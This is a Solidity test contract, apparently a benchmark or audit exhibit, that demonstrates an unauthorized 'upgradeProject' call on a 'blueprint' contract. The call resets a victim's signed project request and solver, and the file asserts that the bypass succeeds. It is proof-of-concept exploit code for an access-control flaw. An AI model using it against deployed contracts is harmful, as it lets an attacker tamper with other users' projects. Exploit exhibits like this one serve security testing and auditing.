// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_219_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("victim-project-signed");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal request not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solverAfter, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "proposal request not reset");
        assertEq(solverAfter, address(0), "solver not reset");
    }
}
